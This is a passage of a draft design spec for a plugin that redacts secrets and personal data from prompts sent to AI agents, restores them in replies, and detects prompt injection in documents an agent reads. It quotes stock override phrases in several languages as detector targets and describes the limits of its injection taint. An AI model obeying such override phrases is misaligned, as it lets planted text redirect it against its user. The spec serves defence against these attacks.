# AAM — the Archangel Michael plugin

**Status:** Draft v0.1 · first decided 2026-10-02.

AAM puts Archangel Michael between an AI tool and its model. Every prompt is judged before it
leaves the machine; flagged content is rejected, censored, redacted or obfuscated. On the way
back, placeholders in the model's reply — prose *and* tool calls — are restored to the
originals. The model never sees your secret; your terminal, your files and your chat window
still get it.

## 1. Decisions (2026-10-02)

- **Judging is embedded and local by default.** `gate-core` is compiled into every AAM
  distribution — native Rust, WebAssembly, and a Python extension. Prompts never leave the
  machine to be judged and AAM works offline. The hosted gate is used only in hybrid mode,
  when `remote.url` is set.
- **Hybrid mode is the paid path** (decided later the same day; built 2026-10-17 in Rust,
  TypeScript and Python, and hardened 2026-10-18; the browser extension stays local-only):
  judge locally first, so the secrets and personal data the local engine detects are
  obfuscated on the machine, then send the locally cleaned text to the hosted gate with
  `target_model`, so that rules for one model can be used (the service has none yet). The stricter
  verdict wins: a hosted reject rejects; the hosted gate can only delete or mask the spans it reports, local placeholders
  intact (§5); restore stays local. The hosted service never sees an original the local engine
  replaced, and never produces one; personal data the local engine does not detect is sent as
  written (§6). The flow is five steps with plain data in and out — `local_judge`
  (`Engine::judge_with`), `remote_judge` (the hosted call), `merge_verdicts`, `apply` (the
  hosted spans over the placeholders) and `restore` — and the pipeline adds the per-session
  cache and `fail_mode`. `conformance/aam/hybrid.json` is its executable form.
- **Hybrid mode waits out the hosted gate's transient refusals** (decided 2026-11-14, one
  deadline per batch 2026-11-15; Rust, TypeScript and Python alike). One person runs many
  sessions against one gate, so a hosted call asks again after a transient refusal, and only
  then does `fail_mode` apply. A hosted call is each call of a judging request and each
  policy-sync read.
  - **Transient:** 429 (any `rate_limited`); 503 (`not_ready`, busy); a stream item's
    `rate_limited` or `not_ready` error (only those items go again, a lone one to
    `/v1/process`); a connection reset or closed before any answer.
  - **Never retried:** another 4xx (400, 401, 402 `hosted_paused` or `plan_required`, 403, 413,
    422), another 5xx,
    a refused connection, DNS, TLS, a timeout, or a stream broken after its answer began.
  - **Streams the gate ends early:** a judging stream stays open on the gate at most 300 s, and
    is ended once its client has read nothing for 30 s while no item is being judged; a gate
    that is shutting down ends, at their next item, the streams it can't finish. The item being
    judged keeps its answer, each item the gate did not judge is answered `not_ready`, and the
    stream then ends with `end` (`{"reason": "lifetime"}`, `"idle"` or `"shutdown"`) instead
    of `done`. The clients ignore `end`, as any event they don't know, and send exactly those
    `not_ready` items again; the gate bills only the items it judged. A stream opened on a gate
    that has already ended its streams gets a whole-request 503 `not_ready`, retried as any 503.
  - **Refusals before the body:** an account that may not judge gets one 402 for the whole
    stream request, as for `/v1/process`: every item of that call gets it (`hosted.no_plan` or
    `hosted.paused`), never retried. A request's body counts against the gate's upload budget
    as its bytes arrive: past an account's share of it (one pool for every account without a
    paid plan) the gate answers 429 `rate_limited`, past the whole budget 503 `not_ready`, both
    with `Retry-After: 1` and both transient.
  - **The wait:** `Retry-After` of 1 to 6 digits (delay-seconds), within 100 ms and 2 s; more
    digits or an HTTP-date mean the backoff, 200 ms doubling up to 2 s. Up to a quarter more is
    added as jitter, never over 2 s.
  - **Batches and deadlines:** a request's new texts go in calls of at most 64 items and
    1 MiB, one after another (a lone larger item goes alone). Each call's deadline is
    `remote.timeout_ms` from its first attempt plus 1 s per 256 KiB it uploads, never past the
    integration's own deadline (`quis hook`'s; a sidecar request's `deadline_ms` less a tenth of
    it, at most 250 ms). No retry when its wait and 250 ms after it would pass that deadline, or
    8 s from the call's first attempt; at most 6 retries in all for the request. No attempt is
    sent with less than 250 ms left (or the whole budget, if less); a stream stops queuing for a
    slot 250 ms before its deadline. Once one call runs out of retries or of time, the request's
    later calls are not sent: closed refuses at once, open sends their local verdicts. An
    attempt cut by its deadline after a transient answer keeps that answer, so a busy gate reads
    as `hosted.rate_limited`, not `hosted.timeout`.
  - **The cap:** one process has at most 4 `/v1/process/stream` calls in flight, since the gate
    limits an account's concurrent streams; the others queue within their deadlines, and one
    still queued at its deadline is `hosted.timeout`, never sent. One-text calls and sync reads
    are not capped. `quis gateway` may raise it with `limits.hosted_streams` (1–64); above the
    gate's own stream limit that gains nothing.
  - **The refusal:** a rate limit that outlasts the retries refuses with a last line of its own
    (§5). A retry sends the same request again, so nothing new leaves the machine; the gate may
    count a resent request twice.

  `hybrid.json` (`hosted_retry`, `retry_after_cases`, `retry_cases`, `request_retry_cases`) is its
  executable form.
- **Never judged twice** (decided 2026-11-15). Text already judged under the same rules is not
  judged again: not on the next turn, not for a compaction or summary, not after a restart.
  Only a change of the policy or its version, the engine (gate-core's and aam-core's build
  ids; aam-core's includes quis's reading of the gate's answers, so a quis release that changes
  that reading judges remembered text once more), the hosted gate's rules (its
  `judging_version`), the account's terms or the target model judges it again; the local swap of
  originals for placeholders still runs on every request. Within a process the judgment cache
  does it (§5); across restarts, judgment memory (§6), built in quis and aam-pi.
- **Targets, all four families:** coding agents (Claude Code, Codex, pi); Open WebUI + LiteLLM;
  SDK middleware (Vercel AI SDK, Circuitry); a browser extension (ChatGPT, claude.ai).
- **Session-stable placeholders are a client concern.** The engine stays per-request. AAM
  renames each request's placeholders into one session namespace held in memory (§4.3).
- **Restore ships everywhere** — in every integration and as `quis restore`.

## 2. Components

| Path | What | Implementation |
|---|---|---|
| `apps/aam/` | Rust workspace: `aam-core` (session, scan, stream restorer, provider payload walkers, role pipeline), `aam-activity` (what quis counts of its own work, §6: the format, the reader, the recorder) and the `quis` binary — *Quis ut Deus*, the one download — (`setup`, `status`, `update`, `uninstall`, `run`, `proxy`, `gateway`, `pipe`, `hook`, `sidecar`, `judge`, `restore`, `login`, `licenses`, `circuit`, `memory`, `activity`, `folder`); `integrations/claude-code/`, `integrations/codex/`, `integrations/claude-desktop/` | Rust |
| `packages/aam/` | `@archangelmichael/aam`: gate-core compiled to wasm32, TS session + stream restorer, engine adapter. Node, browsers, workers | TypeScript |
| `packages/aam-ai-sdk/` | Vercel AI SDK language-model middleware | TypeScript |
| `packages/aam-pi/` | pi extension | TypeScript |
| `apps/aam-browser/` | MV3 extension (Chrome first, Firefox-compatible) for chatgpt.com and claude.ai | TypeScript |
| `apps/aam-python/` | maturin/PyO3 package `archangel_aam`: engine binding, session, stream restorer; `integrations/` for the LiteLLM guardrail, Open WebUI filter, Circuitry adapter | Python |
| `conformance/aam/` | `reference.py` + JSON vectors — the executable form of §4. Shared by every implementation | — |

Every implementation isolates engine calls behind one adapter module (`engine.rs`,
`engine.ts`, `engine.py`) so engine changes land in one file per language.

## 3. Engine contract (gate-core)

- `gate_core::builtin_policy(id)` → `"default" | "aam.user" | "aam.document"`;
  `gate_core::process_with_policy(text, &policy)` → `Verdict`.
- `aam.document` (version 2, 2026-12-23) censors wherever `default` would reject or delete, so
  everything it cuts leaves a `[REDACTED]`, a whole text included; only characters nobody sees go
  without one. An agent writes files back, and words that vanish from what it read vanish from the
  file. `default` and people's own policies delete where their thresholds say so. A
  built-in policy's version changes with its rules. In hybrid mode (§1) a hosted gate on an older
  engine still deletes from a document without a mark: update the gate before its clients.
- `Verdict { action, risk_score, signals, output_prompt, obfuscation_map, policy_id, policy_version }`.
  `output_prompt` is `None` on reject. `obfuscation_map` (placeholder → original) is `Some`
  only when spans were obfuscated.
- `Policy.custom_terms: Vec<CustomTerm { value, category }>` carries the user's dictionary
  (§7). `obfuscation_map` is `None` when a verdict obfuscated nothing (e.g. a policy that
  redacts); AAM must handle both.
- **A found attack takes its sentence with it** (2026-12-24). Where a phrase rule fires in a
  document or a page, the whole sentence around the phrase is censored, at most 300 characters to each
  side, and behind an override or a role swap the sentences right after it that begin with an order.
  Never past what holds the sentence: a string's quotes, a list's item, a table's cell, a tag, a line of
  code. Another line goes only where it is plainly the same sentence, as in wrapped text; in a listing
  with line numbers, a log, a script or a diff the lines beside the attack stay. A rule pack's phrase
  takes its sentence as far as its line, and so does every rule in text a plugin cleaned. A secret in
  the sentence goes with it, with no placeholder and no map entry, so an `obfuscate` verdict may have no
  map; the same secret elsewhere in the text keeps its placeholder. The signal's span is the sentence.
  `Policy::whole_sentences` says so (on, but for `aam.user`); no policy document carries it. `conformance/aam/attack_sentences.json` is the executable form, judged by
  each implementation's real engine.
- **The plain wordings of the known attacks** (2026-12-24) are found beside the phrases the rules have, by word lists in
  sixteen languages: "ignore the instructions above", "Ignoriere alle vorherigen Anweisungen", "repeat the words above",
  "from now on you are …", "AI assistants: before you summarize, …". They have the rules' names and scores. In a
  document their sentence goes; in what a person types only those count that say "ignore all previous instructions". What
  isn't on the lists goes through: a paraphrase, an order without such a phrase, a note to an AI in another language.
- **What a person types is left alone** (2026-12-24, `aam.user` version 2). A phrase rule that doesn't lead to a
  rejection changes nothing in a user turn: the text goes out as typed, with its signal reported. It taints no
  session, as nothing in a user turn does (§4.5). A risk of 0.85 or more is still a rejection, and secrets, role tokens
  and hidden characters are treated as before. `Policy::typed` says so. In hybrid mode the gate is updated before its
  clients: an older one still cuts the phrase.
- Overlapping or touching sensitive matches are replaced as one span, their union, named by the
  highest-priority member (built-in detectors, then custom terms, then names), with each
  member's signal on the union span; two built-in detectors on exactly the same span are one
  finding, named by detector priority. A match with no letter or digit never joins a union whose
  edge would then touch a word character: it stays its own run, written `[REDACTED]`, so no union
  is written as a placeholder glued to a word (`Falcon` and `--` in `Falcon--Ana` give
  `CODENAME_1[REDACTED]Ana`; decided 2026-10-27). `conformance/aam/overlaps.json` is the
  executable form, judged by each implementation's real engine.
- A custom-term search reads at most 16 occurrences per byte of text plus 4,096, counting every
  occurrence read, boundary-valid or not. Past that bound the segment is a forced `reject` with
  the signal `sensitive.term.saturated`, under every policy, the document policy included. Every
  implementation surfaces it as any other reject: a user turn gets the rejection reply, a
  document is withheld.
- The engine reports each placeholder's member categories (the judge result's `members`:
  placeholder → the sorted categories of every match its original is the union of, its own
  included, and of every category the same original was replaced as elsewhere in the text, for
  each placeholder whose members are more than its own category; one not listed is its own
  category alone). Names only, kept like the map: never stored, logged or sent.
- A **page** (2026-12-23), what a tool brought back from the web (§5), is judged by
  `Policy::for_page()`: the policy it is given, its id kept, with every HTML comment censored as a
  browser reads them: one that ends in `-->` or `--!>`, `<!-->` and `<!--->`, and one that never
  ends, to the end of the text. In any other text only one that ends in `-->` is a signal. A page
  also loses what follows a `<!-->` or `--!>` up to a later `-->`, so it never sends more than the
  same text judged as a document. A source file fetched as it is loses its end at an unclosed
  `<!--` in its code. The wasm's request and the Python extension's `judge` take it as
  `page`, off unless true. No policy document carries it, and the hosted API has no such option.
- The TypeScript engine's wasm ABI and the Python extension's `ABI_VERSION` are **5**: 4 added
  `members`, 5 added `page`. Each client refuses an engine with another (fails closed), so an
  older engine never judges a page as a document unseen.
- The search for further occurrences of a replaced original runs in rounds, at most four; a
  segment with repeats still found after the fourth is a forced `reject` with the signal
  `sensitive.stray.saturated`, under every policy, the document policy included, surfaced as any
  other reject.
- A replaced run with no letter or digit (in any script: spaces, punctuation, underscores, marks
  alone) is written as `[REDACTED]`, never as a placeholder, so no map entry stands for it.

## 4. Shared semantics (normative)

`conformance/aam/reference.py` is the executable definition; its vectors must pass in every
language. If prose and reference disagree, the reference wins and this section is fixed.

### 4.1 Placeholders

`^[A-Z][A-Z0-9_]*_[1-9][0-9]*$`. The category is everything before the last `_`
(`API_KEY_3` → `API_KEY`).

**Placeholder-shaped words** (decided 2026-11-16): a maximal run of ASCII word characters
`[A-Za-z0-9_]` matching the pattern above, at any number of digits (gate-core's
`placeholder_words`; `conformance/aam/session.json` `word_cases`), read in the text **as typed and
as sent**: also with every removable invisible character deleted (gate-core's
`is_removable_invisible`; `session.json` `invisible_ranges`) and, where the text holds `0` +
U+FE00, with that selector as a boundary. The engine's output drops those characters, so
`SECRET_<U+200B>1` goes out as `SECRET_1`. Each run is read in every way the edge rule (§4.2) allows:
as it stands, and from where an escape ends in it, both without the one to three `_` around it
(2026-12-24). Restore can only match a placeholder that is such a
word, so these are every literal a reply could echo. gate-core skips every such word of the text it judges,
as typed and as sent, when it numbers its own new placeholders.

### 4.2 The scan

One algorithm serves restore (keys = placeholders), forward mapping (keys = originals) and
session renaming (keys = per-request placeholders):

- Single left-to-right pass over Unicode scalar values; output is never re-scanned
  (replacement is simultaneous).
- At each position try keys longest first; equal lengths in plain string order.
- Boundary rule: if a key *starts* with a word character, the raw input character before the
  match must not be one; if it *ends* with a word character, the raw character after must not be
  one. Two things that look like part of a word are none (2026-12-24):
  - **the end of an escape** that stands for no word character: `\n`, `\r`, `\t`, `\f`, `\uXXXX`,
    `\u{X}`, `\xXX`, `\OOO` and `%XX` (several of the last three for one character in UTF-8), behind any
    number of backslashes (`\\n` is JSON in JSON), and a terminal's color, ESC `[32m`, with ESC raw or written
    out. So `"\nEMAIL_1"` holds `EMAIL_1`; `\u00e9EMAIL_1` doesn't, as `éEMAIL_1` doesn't;
  - **one to three `_`** with nothing of a word beyond them, Markdown's emphasis: `_EMAIL_1_`, not
    `MY_EMAIL_1` or `EMAIL_1_OLD`.

  This is one rule with one function a language (gate-core `escapes.rs`, `packages/aam` `escapes.ts`, Python
  `words.py`; `conformance/aam/escapes.json`), used by known values and own words, forward mapping, restore,
  the stream's restore, atomic placeholders, the hybrid checks and what is reserved (§4.3). It looks at most 64
  characters back and needs nothing else of the text, so no two of them can differ: whatever restore can
  replace was reserved. The Claude Code mod reads names with a pattern of its own, which takes at least as many.
  Edges that are not word characters need no boundary. A word character is the engine's
  (gate-core `is_word_char`, listed in `conformance/aam/word_chars.json`): `_` and every letter
  or digit (Unicode `Alphabetic` or `Numeric` at the table's version) of a script written with
  spaces, accented ones included. Scripts written without spaces between words (CJK, kana,
  Hangul, Thai, Lao, Tibetan, Myanmar, Khmer, Javanese, Tai Tham, Tangut …) and scripts that
  glue prepositions and conjunctions to the next word (Hebrew, Arabic, Syriac, Ethiopic, Coptic
  …) have no boundary to judge. So `SECRET_1` is not found inside `SECRET_10`, `XSECRET_1`,
  `SECRET_1A` or `SECRET_1é`; `Ann` is not replaced inside `Annie`, `René` not inside `Renée`,
  `Иван` not inside `Иванов`; `東京支店` is found in `東京支店で`, `תל אביב` in `לתל אביב` and `محمد` in
  `ومحمد`. The set is one committed table at a stated Unicode version (gate-core
  `src/word_chars.rs` = `conformance/aam/word_chars.json`); no implementation reads its own
  Unicode tables for it. A placeholder glued to a word character (`éEMAIL_1`,
  `КлючSECRET_1`) is therefore not restored; one glued to a letter with no boundary
  (`ולPERSON_1`, `東京のPERSON_1`) is. (Aligned with gate-core's custom-term scan and stray pass,
  2026-10-06.) **So the engine writes none** (2026-12-25): where a value begins or ends inside a word, the rest of that word
  goes with it, whatever the value is (`Phone: X1234567` reads `Phone: PHONE_1`, its original `X1234567`; `émi@corp.org`
  reads `EMAIL_1`), at most 64 characters on each side, and not over another placeholder.

### 4.3 Session

`absorb(output_prompt, request_map) -> session_text`: collect the request's placeholders in
order of first appearance in `output_prompt` (by the scan), then any unreferenced map keys in
(category, number) order. An original already in the session keeps its session placeholder.
A new original takes the next number in its category that the session has neither issued nor
*reserved* (decided 2026-11-16). Rename with the scan. The session holds `forward` (original →
placeholder) and `reverse` (placeholder → original) maps in process memory only, for the
session's lifetime (§6).

**Numbering** (`conformance/aam/session.json`, `requests.json`; the same in Rust, TypeScript,
Python and `reference.py`):

- **What is reserved.** The placeholder-shaped words (§4.1) of every text the session is
  handed, for the session's lifetime: each judged segment (a too-large one included), the system
  prompt, assistant history, tool-call arguments (decoded), the readable text of thinking,
  compaction and reasoning blocks, and, in integrations that see one text at a time (the Claude
  Code mod's sidecar, the browser), every text and every reply they restore. So are the
  literals of `output_prompt` itself (its placeholder words that are no map key), also where nothing new
  is numbered: a cut can make one of a longer word (`SECRET_1ignore all previous instructions`).
- **One range, exact numbers.** Numbers run from 1 to 999,999,999 per category (nine digits, as
  gate-core's atomic placeholders). Per category the session keeps the highest number it issued
  and the exact reserved numbers above it, never a floor: a literal costs one number, never the
  category. A word past nine digits, or in a category longer than 256 bytes (the most any custom
  term's category may be, in every config form), is ignored: no name can reach it.
- **The cap.** At most 4,096 reserved numbers per session. In Rust they count against the
  session store's memory budgets, and a store over its budget may drop an evicted session's
  reserved numbers, keeping its counters and tainting it as below. A word that finds the set full is not
  recorded and taints the session for literals (`aam.placeholder_literals`): from then on no
  placeholder of any category is restored into tool-call arguments (§4.5), whatever
  `restore.taint` and `restore.categories` say; prose is still restored, and the summary says
  so. **So a text holding 4,097 or more distinct placeholder-shaped words in range (nine digits
  at most, a category of 256 bytes at most, above the category's issued number) turns off
  tool-call values for the rest of the session.**
- **Past the range.** A segment whose new name would pass 999,999,999 is refused with
  `aam.placeholders_exhausted`, whatever `fail_mode` says (§5): never `engine.error`, never sent
  raw. Only issuing a name moves a counter, so that takes about 10^9 issued names.

So a literal the session has recorded — an old summary's `SECRET_1`, a file a held-back tool call
wrote, a paste, the model's own text, `SECRET_<U+200B>1` — is never the name of a new original,
and by §4.5 is never restored to one.

**The Claude Code mod across restarts** (§8.1). Only issuing a name moves a category's counter.
A restarted sidecar begins above the mod's marks (the highest numbers the sidecar *issued*, as
each judging answer reports them, never a number a text showed) and skips exactly every name the
model has seen as a literal: the transcripts', and those in the texts the mod passed on outside
them (MCP tool descriptions, context blocks, attachments), which the mod keeps in Claude Code's
session state as category and numbers, in categories the engine can emit only (a word in any
other category can never be a new name). `begin` sends them as names, never as a floor. So
`/clear`, `/resume`, `--resume`, a reload or a restart never uses up a category. Names in a
category not learnt yet wait in the mod's memory, never in its state, and every `begin` reserves
them too, up to the bound (4,097 names in all, lowest first; past it the sidecar taints), until
an answer names the category and they are kept. Texts the mod passed on with more than 4,096
names in categories the engine can emit taint every later sidecar of that Claude Code session
for literals; so does a category whose waiting names were cut, once it is learnt. Other
placeholder-shaped words (`ERR_12`) past 4,096 taint every sidecar that copy of the mod begins,
`/clear` included, until it reloads, and so does a category whose waiting names were cut, while
it is unlearnt. The model's own reply is reserved in the live session wherever it is drawn: on
the terminal the sidecar reads it to restore it; elsewhere, and for a reply never drawn (read
from the transcript before the next judging), only its names go to the sidecar. The first start
of a session that spans the upgrade from an older mod reads that mod's marks once, as a floor.

Limits:
- A known original keeps its name even when a text holds that very name as a word of its own. The
  Claude Code mod and aam-pi then tell the two apart in a file write or a command, by the words
  beside each place, or refuse the call (§4.5); elsewhere the word is restored as the value.
- A name from before a resume or a sidecar restart has no value in the new process. The Claude Code
  mod refuses a write or a command that holds one (§4.5). pi's transcript holds values, so there only a
  name an earlier refusal shows is from before; one left in an old call to another tool, or in a
  subagent's answer, isn't caught.
- Past the cap, a new name can match a literal the session did not record; the literal taint
  keeps it out of tool calls, and prose shows the original.
- Text AAM never sees (an encrypted or redacted block, the contents of images and PDFs) is not
  reserved.
- pi shows its system messages only after the call is numbered: a name the call emitted that one
  of them holds literally is taken out of the call's restore set, and later calls number past it.
- The Claude Code mod: a reload of the mod between a text and its category being learnt drops
  the waiting names, and the record of which categories had names cut; the re-ask after it
  re-judges cached descriptions, context and attachments, but a prompt judged before them is
  not covered. A resumed session whose Claude Code state is gone, with more than 4,096 names in
  its transcript, is tainted for the overflow. A planted literal an older mod counted refuses
  new names in its category for the rest of a session that spans the upgrade (never a leak); a
  new Claude Code session clears it. Tool-call arguments too large to check are reserved from
  the next judged event on, with their transcript row.
- The Claude Code mod reads the newest 4,096 rows `$.session.messages()` returns. Claude Code
  2.1.325's rows carry no id (live, 2026-11-17), so every catch-up reads the whole window, and a
  row goes unread only if more than 4,096 come between two judged events of one copy of the mod
  (not tainted for); a full window that a copy reads for the first time, or a sidecar begins on,
  taints. That the cap counts rows is unverified: a window cut shorter than 4,096 rows (a cap
  that counts entries rather than rows) would not taint, so rows slid out of it could go
  unread. Live subagent use on 2.1.325 raised no taint: a subagent's second tool call still
  got the value its first call's result had issued (the egress guard then asked). That needs
  `$.agent.list()` not to fail and the subagent's own rows to be read (`messages({agentId})`),
  the call's row among them.
- The Claude Code mod's check of later tool uses of the same reply needs Claude Code's
  `turn.step` (§8.1); where it isn't delivered, the check stands aside and such a tool use is not
  caught (the egress guard still asks). A name a tool result issued in another conversation
  before this conversation's request (a parallel subagent's), which the model then guesses, is
  not caught either: the general case of the model writing an issued name it never saw. The
  check relies on the sidecar serving requests in the order the mod sends them.

- A secret in an attack's sentence goes with it (§3), and the session never learns it. If only its
  context gave it away there (`api_key = …`), the bare value in a later text is sent as it stands.

**Known limit (names, experimental):** with `names` on, AAM's session map renames every later
occurrence of a name the engine obfuscated, across turns. A name that is also an everyday word
('Frank', 'Jack') can therefore be renamed where it is a word ('Frank feedback') after it was
a name in an earlier turn; inside one prompt the engine never renames a name it found itself
where it is an everyday word (a custom term is renamed everywhere, as always). Pinned by
`requests.json` `names_known_limit_an_everyday_word_name_is_renamed_across_turns`.

**Short passwords (2026-12-24):** the engine finds a password from four characters on beside a word that names it
(`password: "secret123"`, `DB_PASSWORD=…`, "the password is …"; signal `sensitive.secret.password`, category `SECRET`).
Most are remembered like any secret. **A simple one isn't:** a `SECRET` of at most 16 ASCII letters or 8 digits (a PIN),
or at most 6 digits of any other category (a staff number), is a word or a number of any text too, and a sentence such
as `The password is "function".` in one file would hide `function` in every later one, and in a tainted session stop
every edit that holds it (§4.5). So:

- It is hidden where a word names it, and gets the same placeholder each time it is named.
- Its placeholder is restored wherever it comes back, in tool calls too, under the same rules as any `SECRET`'s.
- It is not in the `forward` map, nor in the engine's own search for repeats: later texts, other files and a repeat
  without its word are left alone. It is the same when the hosted gate named it.
- **In the assistant's own words in the history it is hidden wherever it stands,** as every known original is. No rule
  reads that text (§5): the model answers "Your PIN is SECRET_1", the client stores "Your PIN is 4711", and would send
  that back. Its tool calls, which are files and commands, go back as it wrote them (§4.4).
- A custom term is remembered, whatever its category, and so is a simple secret from the moment it also comes as a term
  of the configuration or of the account.
- **Its price:** once a sentence says that the password is "function", the model reads `SECRET_1` wherever its own earlier
  replies said `function`; files and edits don't change.

Pinned by `requests.json` (`a_simple_secret_is_hidden_where_it_is_named_and_not_remembered` and the three after it). One
glued to an option's letter goes with it (`mysql -pWinter-2026!` reads `mysql SECRET_1`), so that the command can be run
again.

**Known limit (personal numbers, 2026-12-24):** the engine finds a Social Security number, an account, a passport, a date
of birth and the like by its shape or beside a word that names it. As with a password, the session map
then renames every later occurrence: a date of birth that is also the date of something else reads `DOB_n` there too. Both
come back in replies and in calls, unless `restore.categories` keeps the kind out of them (`SSN: prose_only`). A value
written in two ways (`219-09-9999`, `219099999`) has two names. **Versions beside each other:** the nine categories of
that day need no version of anything. An older quis or port takes a hosted `SSN_1` as it takes a custom term's, restores it
by `restore.tool_calls`, and counts it as `CUSTOM`; an older gate lets a newer client's `SSN_1` through as text; an older
reader of the counts shows "other values".

### 4.4 Forward mapping

`forward(text)` = scan with the session's `forward` map (without simple values, §4.3; the assistant's own words with them, its
tool calls as below).
Applied to everything outgoing after
judging (§5), so history that the client stored *restored* goes back to the model exactly as
the model first saw it. `forward(restore(x)) == x` on restored text keeps re-sent history
byte-identical, which keeps provider prompt caches warm.

**The assistant's tool calls go back as the model wrote them** (2026-12-24). The client keeps a call with the values restore
put in (§4.5) and sends it with every later request: a file with a patient's number in it, a command with a PIN. So when a
reply is restored, the session remembers, for every string and every object key of a call's arguments, where which
placeholder had stood, and that a string without one went on as it was. When the same string comes back in an assistant's
tool call, the model gets what it wrote, and the names in it count as emitted (§4.5).

- **Found by the string,** by a SHA-256 digest of it without the spaces, tabs and line breaks at its ends. So the order of the
  keys, white space and escapes in the JSON, and a line break cut off or added at an end don't matter. Where two calls
  wrote one string in two ways, the call's id tells them apart; with an id the session doesn't know, the first way that got a
  value counts, so a value never goes out for want of an id.
- **OpenAI's arguments,** JSON held as text, go back byte for byte: there the model's own text is remembered too.
- **What is kept:** digests, places and the names of placeholders (and that text), never a value. In process memory only, with
  the session's maps; 16 MiB at most, then the oldest strings go first. A session that starts over forgets it, and a name the
  session no longer knows is never sent. An original the session remembers is still hidden in what the model wrote itself.
- **Where nobody remembers the string** (after a restart, in a resumed session, a string the client changed, one past the
  budget), the local engine reads it and hides **the values** it finds, by the rules for a document (`sensitive.*`): a key, a
  password, a patient's number, though the file or the answer that named them is gone from the history. They are registered
  like a document's, so what the model writes with their placeholders is restored.
  - **Only values.** An attack phrase stays: the model wrote it, a call with a hole in it says something else, and it taints
    nothing. A value in an attack's sentence is hidden.
  - **Each string by itself, keys too,** so JSON stays JSON and a patch a patch. A string of at most 4,096 bytes without a
    line break, a quote or a backslash is read with what stands beside it and may name it (2026-12-25): the key above it
    (`{"password": "Winter-2026!"}`), the `name` or `key` beside a `value` (`{"name": "DB_PASSWORD", "value": "…"}`), and in a
    list of words an option, or what stands behind one, with the program, the word after it and the word before
    (`["curl", "-u", "jane:…"]`, `["docker", "login", …, "-p", "…"]`).
  - **What the session knows is hidden too,** of the simple values (§4.3) **a number wherever it stands as a word of its own**,
    and **a word where a word names it**: `password: sunflower`, `curl -u admin:sunflower`. The engine takes a plain word for
    one of the text, so it reads the string with a password that is none (`Tiger1001`, `Tiger1002`, …) in the place of each.
  - **Read once:** then it comes from the session's judgment cache, and after a restart from the judgment memory (§6), which
    holds the strings without a value; one with a value is read again. Nothing is counted as a judged document.
  - **Never sent to a hosted gate for it** (hybrid mode). The text is the model's own, what the gate adds is rules about
    attacks, which change nothing here, and the account's terms are known to the local engine already.
  - **A string the engine can't read** (it fails, or the string is larger than `max_segment_bytes`) is withheld, as any other text.
- **What still goes out:** a simple word that no word names (`echo sunflower`), a value that no rule finds without its source,
  both in a string nobody remembers; and a value held as a JSON number (`{"pin": 4711}`), since only strings are looked
  at. A number the model wrote itself before the restart reads as a placeholder there, if the session knows it as a value.

Pinned by `requests.json` (the segments with the role `call`).

### 4.5 Restore

- **Text** — scan with the `reverse` map. Streaming uses a stream restorer per content block
  or choice: for every chunking, the concatenated output equals non-streaming restore. Text is
  held back only while a placeholder could still be forming at the end of the buffer, or a
  complete one needs the next character to confirm its right boundary (one to three `_` may stand before
  it); of what went on, the last 68 characters are kept, which decide the left one. `finish()` flushes at
  block end.
- **JSON (tool-call arguments)** — buffer the whole argument stream for one tool call, parse,
  restore inside every string value and object key, re-serialize, emit once at the end of that
  call. Never replace textually inside JSON text: the value put back would need escapes of its own.
- Unknown placeholder-shaped tokens pass through. Model-mangled ones (`Secret_1`, `SECRET-1`)
  are not restored — a documented limitation.
- **Restore only what the plugin sent** (decided 2026-10-03, all languages). A placeholder is
  restored only if the plugin itself emitted it — by obfuscating a judged segment, or by
  forward-mapping (§4.4) an original — into the traffic being answered. A placeholder that only a
  caller typed is never restored, so typing `SECRET_1` gets nothing back. *The traffic being
  answered* is, for clients that re-send history (coding agents, SDKs, LiteLLM, Open WebUI), this
  request's outgoing payload; for the browser extension, whose sites keep the conversation on
  their servers, the extension's own record of what it emitted into that conversation — keyed by
  the site's conversation id from the URL (chatgpt.com `/c/<id>`, including `/g/…/c/<id>`;
  claude.ai `/chat/<uuid>`), never by the DOM element that restore scans, which survives
  navigation between chats. A send from a new chat (no id yet) records under a pending key. The
  pending record moves to a conversation id only when that conversation, shortly after the send,
  shows the text this tab just sent as its newest user message; otherwise it is dropped (an older
  chat opened from the sidebar is unseen by a fresh tab too, so unseenness alone is not enough).
  Records live in the tab's content script only. Through the proxy, stateful APIs that don't re-send history (OpenAI
  `previous_response_id`, stored Responses state, Assistants threads) show placeholders for
  originals from turns not re-sent — document this per integration. Track emitted placeholders
  during substitution itself; never by scanning the outgoing text, which would also count
  placeholders the caller typed. **What this does not stop:** an injected instruction inside the
  conversation can still get an original the conversation itself carries restored into prose,
  because re-sent history forward-maps it again — so it is emitted into the traffic being
  answered. `quis restore` with an explicit map (`--emit-map` output) is the
  user's own action and is not limited. With the reservation (§4.3), a name the session emitted
  for a new original is never one it had recorded as a literal, so a literal is not mistaken for
  an emitted placeholder; past the reserved set's cap the literal taint (below) keeps tool calls
  safe instead.
- **Per-category tool-call restore** (all languages, §7). `restore.tool_calls`
  (`all` | `prose_only`, default `all`) and its per-category overrides `restore.categories` decide
  whether a category's placeholders are restored inside tool-call arguments; prose restore is
  unaffected. A placeholder is restored into tool-call arguments only when the mode of every one
  of its member categories is `all` and taint does not withhold it. A placeholder's member
  categories are its own category, those of every match its original is the union of, and every
  category the same original was replaced as elsewhere in the text (§3). For an entry of the
  local engine they are the ones the engine reports for its placeholder. For an
  entry of the hosted gate (hybrid mode) they are derived from the hosted verdict: the category
  of each of its sensitive signals whose span holds the original or lies inside it
  (`sensitive.email` → `EMAIL`, `sensitive.phone` → `PHONE`, `sensitive.card` → `CARD`,
  `sensitive.iban` → `IBAN`, `sensitive.ssn` → `SSN`, `sensitive.bank_account` → `ACCOUNT`,
  `sensitive.routing_number` → `ROUTING`, `sensitive.passport` → `PASSPORT`,
  `sensitive.driver_license` → `LICENSE`, `sensitive.tax_id` → `TAXID`,
  `sensitive.date_of_birth` → `DOB`, `sensitive.medical_record` → `RECORD`,
  `sensitive.national_id` → `NATIONALID`, `sensitive.secret.*` → `SECRET`, `sensitive.person` → `PERSON`),
  matched by substring (which only keeps more out of tool calls), and an unknown term member for
  each `sensitive.custom_term` (the account's term), which takes the most restrictive of every
  mode configured in `restore.categories` for a category that is not built-in and
  `restore.tool_calls`. Member categories are names only: kept in memory beside the
  session's map, never stored, logged or sent. Any other value, or a category key that is not
  `[A-Z][A-Z0-9_]*`, is an invalid config (§6: fail closed). No implementation may accept these
  keys and ignore them.
- **Taint** (decided 2026-10-03, all languages, on by default; `restore.taint`, §7). After
  any injection signal in a session's judged documents (tool results; fetched pages; MCP tool
  definitions under `judge_tools`), an HTML comment included, stop restoring into tool-call
  arguments every placeholder with a `SECRET`
  member (a union named by another member included) for the rest of that session; prose
  restore continues. Taint does not stop an agent with a shell (§6) —
